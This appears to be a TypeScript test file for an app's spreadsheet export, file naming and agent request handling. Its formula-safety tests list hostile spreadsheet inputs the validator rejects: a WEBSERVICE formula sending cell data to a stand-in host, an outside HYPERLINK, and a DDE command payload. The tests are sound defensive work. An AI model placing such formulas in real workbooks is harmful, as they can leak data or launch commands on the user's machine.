  assert.ok(isSafeFormula('SUM(B2:B9)*2'))
  assert.ok(isSafeFormula('IF(A1>0,"yes","no")'))
  assert.ok(!isSafeFormula('WEBSERVICE("https://x.example/?q="&A1)'), 'no calling out')
  assert.ok(!isSafeFormula('HYPERLINK("https://x.example","click")'))
  assert.ok(!isSafeFormula("'[other.xlsx]Sheet1'!A1"), 'no other workbooks')
  assert.ok(!isSafeFormula('cmd|\'/c calc\'!A0'), 'no DDE')
  assert.ok(isSafeFormula('CONCAT("WEBSERVICE(", A1)'), 'a function name inside a string is just text')
  assert.deepEqual(sheetNames(['Q1/Q2', 'q1 q2', '', 'A very long sheet name that goes on and on', 'History']), ['Q1 Q2', 'q1 q2 (2)', 'Sheet3', 'A very long sheet name that goe', 'History 1'])

  const blob = buildWorkbook([{ name: 'S', rows: [['Name', 'When', 'Total'], ['A', '2026-02-30', '=WEBSERVICE("u")'], ['B', '2026-02-28', '=MEDIAN(C2:C2)'], ['C', '0042', '7'], ['D', '', '=C4*6']] }])
  const files = await readZipEntries(await blob.arrayBuffer(), () => true)
  const sheet = new TextDecoder().decode(files.get('xl/worksheets/sheet1.xml'))
  // Text is in the shared-strings table, as Excel writes it: index i is the i-th distinct string.
  const shared = [...new TextDecoder().decode(files.get('xl/sharedStrings.xml')).matchAll(/<si><t xml:space="preserve">(.*?)<\/t><\/si>/g)].map((m) => m[1])
  const textAt = (ref: string) => {
    const m = new RegExp(`<c r="${ref}"[^>]*t="s"[^>]*><v>(\\d+)</v></c>`).exec(sheet)
    return m ? shared[Number(m[1])] : undefined
  }
  assert.match(sheet, /<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"\/>/)
  assert.match(sheet, /<c r="A1" s="1" t="s">/, 'header in the bold style')
  assert.equal(textAt('A1'), 'Name')
  assert.equal(textAt('B2'), '2026-02-30', 'an impossible date stays text')
  assert.equal(textAt('C2'), '=WEBSERVICE(&quot;u&quot;)', 'an unsafe formula is written as text')
  assert.doesNotMatch(sheet, /WEBSERVICE/, 'never as a formula')
  assert.match(sheet, /<c r="B3" s="2"><v>46081<\/v><\/c>/, 'a real date is a date')
  assert.match(sheet, /<c r="C3"><f>MEDIAN\(C2:C2\)<\/f><\/c>/, 'it cannot be worked out here: no value is invented')
  assert.match(sheet, /<c r="C5"><f>C4\*6<\/f><v>42<\/v><\/c>/, 'a computable formula carries its value')
  assert.equal(textAt('B4'), '0042', 'leading zeros are kept as text')
  assert.match(sheet, /<c r="C4"><v>7<\/v><\/c>/)
  assert.match(new TextDecoder().decode(files.get('[Content_Types].xml')), /sharedStrings\.xml/)
  assert.match(new TextDecoder().decode(files.get('xl/_rels/workbook.xml.rels')), /Target="sharedStrings\.xml"/)
  const wb = new TextDecoder().decode(files.get('xl/workbook.xml'))
  assert.match(wb, /fullCalcOnLoad="1"/)
  assert.equal(rowsToCsv([['-5', '+1', '@x']]), '﻿-5,\'+1,\'@x\r\n')
})

test('formats, names and new-version formats', () => {
  assert.equal(withExtension('Report', 'docx'), 'Report.docx')
  assert.equal(withExtension('Report.md', 'docx'), 'Report.docx')
  assert.equal(withExtension('v1.2 notes', 'txt'), 'v1.2 notes.txt')
  assert.equal(withExtension('a/b\\c', 'md'), 'a b c.md')
  assert.equal(versionFormat('scan.PDF'), 'docx')
  assert.equal(versionFormat('book.xlsm'), 'xlsx')
  assert.equal(versionFormat('deck.pptx'), 'pptx')
  assert.equal(versionFormat('photo.png'), null)
  assert.deepEqual(buildFile('docx', {}, 'x'), { error: 'A docx file is written from "markdown", which is missing or empty.' })
  assert.deepEqual(['a.docx', 'a.PDF', 'a.docm', 'a.xlsm', 'a.txt', 'a.csv', 'a.png'].filter(canReplace), ['a.docx', 'a.txt', 'a.csv'], 'the others would become something else')
})

// ── Requests, saved conversations, limits ─────────────────────────────────────

function xworkConversation(transcript: WireMessage[]): Conversation {
  return {
    v: 1, id: 'c', title: '', createdAt: '', updatedAt: '', modelId: XWORK_MODEL.id, mode: 'agent', agent: 'xwork', language: 'fr',
    transcript, meta: transcript.map(() => ({ at: '' })), tools: {}, access: { workspace: false, shareAll: false, sharedDocs: [] },
  }
}

test('an XWork request names the agent and carries XWork\'s tools; old files make way for new ones', () => {
  const big = 'A'.repeat(Math.floor(XWORK_FILE_BUDGET * 0.6))
  const transcript: WireMessage[] = [
    { role: 'user', content: [{ type: 'text', text: 'read both' }] },
    { role: 'assistant', content: [{ type: 'tool_use', id: 't1', name: 'read_file', input: { id: 'a' } }] },
    { role: 'user', content: [{ type: 'tool_result', tool_use_id: 't1', content: '"a.pdf"', media_type: 'application/pdf', data: big, title: 'a.pdf' }] },
    { role: 'assistant', content: [{ type: 'tool_use', id: 't2', name: 'read_file', input: { id: 'b' } }] },
    { role: 'user', content: [{ type: 'tool_result', tool_use_id: 't2', content: '"b.pdf"', media_type: 'application/pdf', data: big, title: 'b.pdf' }] },
  ]
  const conv = xworkConversation(transcript)
  const req = buildRequest(conv, XWORK_MODEL)
  assert.equal(req.agent, 'xwork')
  assert.equal(req.mode, 'agent')
  assert.equal(req.language, 'fr')
  assert.deepEqual(req.tools?.map((x) => x.name), XWORK_TOOLS.map((x) => x.name))
  const older = req.messages[2].content[0]
  const newer = req.messages[4].content[0]
  assert.equal(older.data, undefined, 'the older PDF is left out')
  assert.match(older.content ?? '', /left out of this request/)
  assert.equal(newer.data, big, 'the newest PDF is kept')
  assert.equal(transcript[2].content[0].data, big, 'the stored transcript is never rewritten')

  // A general conversation is unchanged: no agent, its own tools.
  const general = buildRequest({ ...conv, agent: undefined, modelId: 'gemini/x' }, { ...XWORK_MODEL, id: 'gemini/x' })
  assert.equal(general.agent, undefined)
  assert.ok(!general.tools?.some((x) => x.name === 'create_file'))
  assert.deepEqual(limitFiles([{ role: 'user', content: [{ type: 'image', media_type: 'image/png', data: 'x'.repeat(10) }] }], 5)[0].content[0].type, 'text')
})

test('a saved conversation keeps no copy of the files XWork read', () => {
  const conv = xworkConversation([
    { role: 'user', content: [{ type: 'image', media_type: 'image/png', data: 'cGljdHVyZQ==' }] },
    { role: 'user', content: [{ type: 'tool_result', tool_use_id: 't', content: '"a.pdf"', media_type: 'application/pdf', data: 'JVBERg==', title: 'a.pdf' }] },
  ])
  const stored = forStorage(conv)
  assert.equal(stored.transcript[0].content[0].data, 'cGljdHVyZQ==', 'what the person attached is theirs to keep')
  const r = stored.transcript[1].content[0]
  assert.equal(r.data, undefined)
  assert.equal(r.media_type, undefined)
  assert.match(r.content ?? '', /not kept when the conversation was saved/)
  assert.equal(conv.transcript[1].content[0].data, 'JVBERg==', 'the open conversation keeps it in memory')
  const plain = xworkConversation([{ role: 'user', content: [{ type: 'text', text: 'hi' }] }])
  assert.equal(forStorage(plain), plain)
})

test('a long XWork request pauses at its time limit, between steps', async () => {
  let clock = 0
  const conv = xworkConversation([{ role: 'user', content: [{ type: 'text', text: 'organise everything' }] }])
  let n = 0
  const deps: TurnDeps = {
    now: () => clock,
    deadline: 1000,
    async stream(_req, onEvent: (e: StreamEvent) => void) {
      n += 1
      onEvent({ type: 'start', model: XWORK_MODEL.id, provider: 'anthropic' })
      onEvent({ type: 'tool_use_start', index: 0, id: `t${n}`, name: 'list_files' })
      onEvent({ type: 'tool_use', index: 0, id: `t${n}`, name: 'list_files', input: {} })
      onEvent({ type: 'done', stop_reason: 'tool_use' })
    },
    async executeTools(calls) { clock += 600; return calls.map((c) => ({ type: 'tool_result' as const, tool_use_id: c.id, content: '[]' })) },
    onLive() {},
    onCommit() {},
  }
  const out = await runTurn(conv, XWORK_MODEL, deps, new AbortController().signal)
  assert.equal(out.status, 'time_limit')
  assert.equal(n, 2, 'the step in progress finished; no new one started after the deadline')
  assert.equal(conv.transcript[conv.transcript.length - 1].role, 'user', 'it can continue from here')
})
